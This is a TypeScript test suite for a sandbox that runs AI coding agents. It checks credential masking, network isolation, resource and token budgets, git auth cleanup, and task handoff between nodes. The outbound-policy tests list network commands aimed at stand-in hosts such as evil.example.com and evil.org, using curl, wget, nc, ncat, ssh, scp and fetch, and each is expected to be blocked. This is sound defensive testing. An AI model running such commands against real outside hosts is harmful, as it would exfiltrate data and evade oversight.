import test, { type TestContext } from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { createServer } from "node:net";
import { on, once } from "node:events";
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  realpathSync,
  rmSync,
  statSync,
  writeFileSync,
} from "node:fs";
import { join, dirname } from "node:path";
import { tmpdir } from "node:os";
import { WebSocketServer, type WebSocket } from "ws";
import { createDefaultSandboxPolicy } from "@aifc/protocol";
import {
  buildBubblewrapCommand,
  buildDockerCommand,
  checkOutboundPolicy,
  OutboundBlockedError,
  runGuarded,
  backend,
  detectAvailableSandboxBackends,
} from "../sandbox.js";
import { resolveDriverCommand } from "../drivers/index.js";
import { DailyUsage, TokenBudgetTracker } from "../resource-guard.js";
import { withGitAuth } from "../mirror-worktree.js";
import { startBridge } from "../bridge-client.js";

function temp(t: TestContext) {
  const path = realpathSync(mkdtempSync(join(tmpdir(), "aifc-r3-")));
  t.after(() => rmSync(path, { recursive: true, force: true }));
  return path;
}
const outboundPolicy = { enforceAllowlist: true, allowedDomains: ["api.github.com"] };
function run(cwd: string, script: string, policy: ReturnType<typeof createDefaultSandboxPolicy>) {
  return runGuarded(
    resolveDriverCommand("codex", "", script),
    cwd,
    {},
    policy,
    AbortSignal.timeout(6000),
    () => {},
  );
}

test("backend discovery checks executables without launching them", (t) => {
  const dir = temp(t);
  for (const binary of ["bwrap", "docker"])
    writeFileSync(join(dir, binary), "#!/bin/sh\nexit 1", { mode: 0o700 });
  const path = process.env.PATH;
  try {
    process.env.PATH = dir;
    const found = detectAvailableSandboxBackends();
    assert.ok(found.includes("process-guarded") && found.includes("docker") && found.includes(backend));
    assert.equal(found.includes("bubblewrap"), process.platform === "linux");
  } finally {
    process.env.PATH = path;
  }
});

test("offline builders mask credentials, isolate networking and bound Docker resources", (t) => {
  const home = temp(t),
    cwd = join(home, "repo");
  for (const name of ["repo", ".ssh", ".aws", ".gnupg", ".kube"]) mkdirSync(join(home, name));
  const policy = createDefaultSandboxPolicy(cwd, {
    outboundPolicy: { enforceAllowlist: true, allowedDomains: [] },
    resourceLimits: { maxCpuPct: 75, maxMemoryMb: 256 },
  });
  const old = process.env.HOME;
  try {
    process.env.HOME = home;
    const b = buildBubblewrapCommand(cwd, policy, "echo", ["ok"]).args;
    assert.ok(b.includes("--unshare-net"));
    assert.deepEqual(b.slice(1, 4), ["--ro-bind", "/", "/"]);
    const d = buildDockerCommand(cwd, policy, "echo", ["ok"], {
      PATH: "/bin",
      AIFC_RUN_ID: "abc",
      AIFC_NODE_TOKEN: "secret",
      AIFC_NODE_TOKENS: "secret",
      AIFC_GIT_AUTH_TOKEN: "secret",
    }).args;
    for (const name of [".ssh", ".aws", ".gnupg", ".kube"]) {
      assert.equal(b[b.indexOf(join(home, name)) - 1], "--tmpfs");
      assert.ok(!d.some((v) => v.includes(name)));
    }
    assert.ok(d.includes("AIFC_RUN_ID=abc") && !d.join(" ").includes("secret"));
    for (const [key, value] of [
      ["--network", "none"],
      ["--memory", "256m"],
      ["--cpus", "0.75"],
    ])
      assert.equal(d[d.indexOf(key) + 1], value);
  } finally {
    process.env.HOME = old;
  }
});

test("outbound policy checks URLs, bare hosts and domain boundaries before spawning", async (t) => {
  const cwd = temp(t),
    policy = createDefaultSandboxPolicy(cwd, { outboundPolicy });
  for (const cmd of [
    "curl https://evil.example.com",
    "wget api.github.com.evil.org",
    "nc 127.0.0.1 80",
    "ncat evil.org 80",
    "ssh user@evil.org",
    "scp a user@evil.org:b",
    "fetch('wss://evil.org')",
    "git@evil.org:repo",
    "ssh://git@evil.org",
  ])
    assert.throws(() => checkOutboundPolicy(cmd, policy), OutboundBlockedError);
  checkOutboundPolicy("curl https://sub.API.github.com", policy);
  assert.throws(
    () =>
      checkOutboundPolicy(
        "curl $HOST",
        createDefaultSandboxPolicy(cwd, {
          outboundPolicy: { enforceAllowlist: true, allowedDomains: [] },
        }),
      ),
    OutboundBlockedError,
  );
  await assert.rejects(run(cwd, "echo https://evil.example.com", policy), OutboundBlockedError);
  assert.equal(await run(cwd, "echo https://api.github.com", policy), 0);
});

test("offline Seatbelt denies a direct TCP connection", { skip: backend !== "seatbelt" }, async (t) => {
  const cwd = temp(t);
  const server = createServer((socket) => socket.end());
  server.listen(0, "127.0.0.1");
  t.after(() => {
    server.close();
  });
  await once(server, "listening");
  const address = server.address();
  assert.ok(address && typeof address === "object");
  const script = `node -e 'require("net").connect(${address.port},"127.0.0.1").on("error",e=>process.exit(e.code==="EPERM"?42:1))'`;
  assert.equal(await run(cwd, script, createDefaultSandboxPolicy(cwd)), 0);
  assert.equal(
    await run(
      cwd,
      script,
      createDefaultSandboxPolicy(cwd, {
        outboundPolicy: { enforceAllowlist: true, allowedDomains: [] },
      }),
    ),
    42,
  );
});

test("memory watchdog terminates an allocating process group", async (t) => {
  const cwd = temp(t);
  await assert.rejects(
    run(
      cwd,
      `node -e 'global.buf=Buffer.alloc(67108864,1);setTimeout(()=>{},15000)' && echo done`,
      createDefaultSandboxPolicy(cwd, { resourceLimits: { nice: 1, maxMemoryMb: 32 } }),
    ),
    /memory_limit_exceeded/,
  );
});
test("token marker interrupts a running task", async (t) => {
  const cwd = temp(t);
  await assert.rejects(
    run(
      cwd,
      "echo '[aifc:tokens=5000]' >&2 && sleep 15",
      createDefaultSandboxPolicy(cwd, { resourceLimits: { taskTokenBudget: 1000 } }),
    ),
    /budget_exceeded/,
  );
});
test("daily usage spans dispatches and replaces estimates with split markers", () => {
  const daily = new DailyUsage();
  const a = new TokenBudgetTracker({}, daily);
  a.record("stdout", "12345678");
  assert.equal(a.tokensUsed, 2);
  a.record("stderr", '{"total_tokens": 1');
  a.record("stderr", "23}");
  assert.equal(a.tokensUsed, 123);
  const b = new TokenBudgetTracker({ dailyTokenBudget: 125 }, daily);
  assert.throws(() => b.record("stdout", '{"tokensUsed":3}'), /budget_exceeded/);
});
test("scoped askpass validates expiration, answers prompts and cleans up on failure", async () => {
  const grant = { username: "bot", token: "sample", expiresAt: Date.now() + 60000 };
  await assert.rejects(
    withGitAuth({ ...grant, expiresAt: 0 }, async () => {}),
    /expired/,
  );
  let script = "";
  await assert.rejects(
    withGitAuth(grant, async (env) => {
      script = env.GIT_ASKPASS!;
      assert.equal(statSync(dirname(script)).mode & 0o777, 0o700);
      for (const [prompt, value] of [
        ["Username", "bot"],
        ["Password", "sample"],
      ])
        assert.equal(execFileSync(script, [prompt], { env, encoding: "utf8" }).trim(), value);
      throw Error("transport failed");
    }),
    /transport failed/,
  );
  assert.ok(script && !existsSync(dirname(script)));
  await withGitAuth(grant, async (env) => {
    script = env.GIT_ASKPASS!;
  });
  assert.ok(!existsSync(dirname(script)));
});

test(
  "idle preemption transfers tracked and untracked files to a second node and passes gate",
  { timeout: 20000 },
  async (t) => {
    const home = temp(t),
      root = join(home, "repo");
    const git = (cwd: string, ...args: string[]) =>
      execFileSync("git", args, { cwd, encoding: "utf8", stdio: "pipe" }).trim();
    git(home, "init", "-b", "main", root);
    git(root, "config", "user.name", "Test");
    git(root, "config", "user.email", "test@example.invalid");
    writeFileSync(join(root, "README.md"), "original\n");
    git(root, "add", ".");
    git(root, "commit", "--no-gpg-sign", "-m", "base");
    const server = new WebSocketServer({ host: "127.0.0.1", port: 0 });
    t.after(() => {
      server.close();
    });
    await once(server, "listening");
    const address = server.address();
    assert.ok(address && typeof address === "object");
    const url = "ws://127.0.0.1:" + address.port;
    let idle = 90;
    async function connect(nodeId: string) {
      const stop = startBridge(
        {
          nodeId,
          home: join(home, nodeId),
          server: url,
          token: "sample",
          repos: [root],
          threshold: 1,
          preempt: true,
          readIdle: () => idle,
        },
        {
          dialects: ["codex"],
          supportsWorktree: true,
          supportsEphemeralMirror: true,
          maxConcurrentSlots: 1,
          sandboxBackends: [backend],
        },
      );
      t.after(stop);
      const [ws] = (await once(server, "connection")) as [WebSocket];
      const messages = on(ws, "message", { signal: AbortSignal.timeout(16000) });
      const send = (frame: object) => ws.send(JSON.stringify(frame));
      const read = async () => JSON.parse((await messages.next()).value![0].toString());
      send({ type: "event", event: "node.bridge.ready" });
      assert.equal((await read()).type, "node.register");
      send({ type: "node.register_ok", nodeId, heartbeatIntervalMs: 30000 });
      assert.equal((await read()).type, "node.heartbeat");
      let seq = 0;
      async function rpc(method: string, params: object) {
        send({ type: "req", method, params, id: String(++seq) });
        const frame = await read();
        assert.equal(frame.ok, true, JSON.stringify(frame));
        return frame.result;
      }
      const work = await rpc("worktree.provision", {
        repoRoot: root,
        baseRef: "main",
        mode: "new-child",
        branchName: "feature-" + nodeId,
        dispatchId: nodeId,
      });
      async function execute(input: object) {
        await rpc("dispatch.execute", {
          ...work,
          dispatchId: nodeId,
          runId: "r",
          taskId: "task",
          prompt: "test",
          dialect: "codex",
          ...input,
        });
        let frame = await read();
        assert.equal(frame.activeSlots, 1);
        let logs = "";
        while ((frame = await read()).event === "dispatch.log") {
          logs += frame.data.chunk;
          if (logs.includes("ready-for-preemption")) idle = 1;
        }
        assert.equal((await read()).activeSlots, 0);
        return { ...frame, logs };
      }
      return { work, execute, rpc };
    }
    const a = await connect("a");
    const pre = await a.execute({
      priority: "idle",
      command:
        "mkdir src && echo feature > src/new-feature.ts && echo changed > README.md && echo ready-for-preemption && sleep 30",
    });
    assert.equal(pre.event, "node.preempted", JSON.stringify(pre));
    assert.ok(!existsSync(a.work.worktreePath));
    const { wipPatch, baseCommitSha, uncommittedFiles } = pre.data;
    assert.equal(baseCommitSha, git(root, "rev-parse", "HEAD"));
    assert.deepEqual(uncommittedFiles.sort(), ["README.md", "src/new-feature.ts"]);
    assert.match(wipPatch, /README\.md/);
    assert.match(wipPatch, /src\/new-feature\.ts/);
    assert.doesNotMatch(wipPatch, /\.aifc-runtime/);
    const b = await connect("b");
    const denied = await b.execute({
      command: "curl https://evil.example.com",
      sandboxPolicy: createDefaultSandboxPolicy(b.work.worktreePath, { outboundPolicy }),
    });
    assert.equal(denied.data.reason, "network_blocked");
    const overBudget = await b.execute({
      command: "echo '[aifc:tokens=10]'",
      gateCommand: "echo '[aifc:tokens=11]' && sleep 15",
      sandboxPolicy: createDefaultSandboxPolicy(b.work.worktreePath, {
        resourceLimits: { taskTokenBudget: 20 },
      }),
    });
    assert.equal(overBudget.data.reason, "budget_exceeded");
    const done = await b.execute({
      resumeWipPatch: { artifactId: "patch-id", patch: wipPatch, baseCommitSha },
      command:
        "git add README.md src/new-feature.ts && git commit --no-gpg-sign -m resumed && echo '[aifc:tokens=123]'",
      gateCommand: "grep changed README.md && grep feature src/new-feature.ts",
    });
    assert.equal(done.event, "dispatch.completed", JSON.stringify(done));
    assert.equal(done.data.gatePassed, true, done.logs);
    assert.equal(done.data.tokensUsed, 123);
    assert.equal(done.data.wipAppliedArtifactId, "patch-id");
    assert.match(done.logs, /Resumed WIP patch patch-id applied/);
    assert.equal(git(root, "show", done.data.commitSha + ":README.md"), "changed");
    assert.equal(git(root, "show", done.data.commitSha + ":src/new-feature.ts"), "feature");
    await b.rpc("worktree.cleanup", { ...b.work, repoRoot: root, force: true });
  },
);
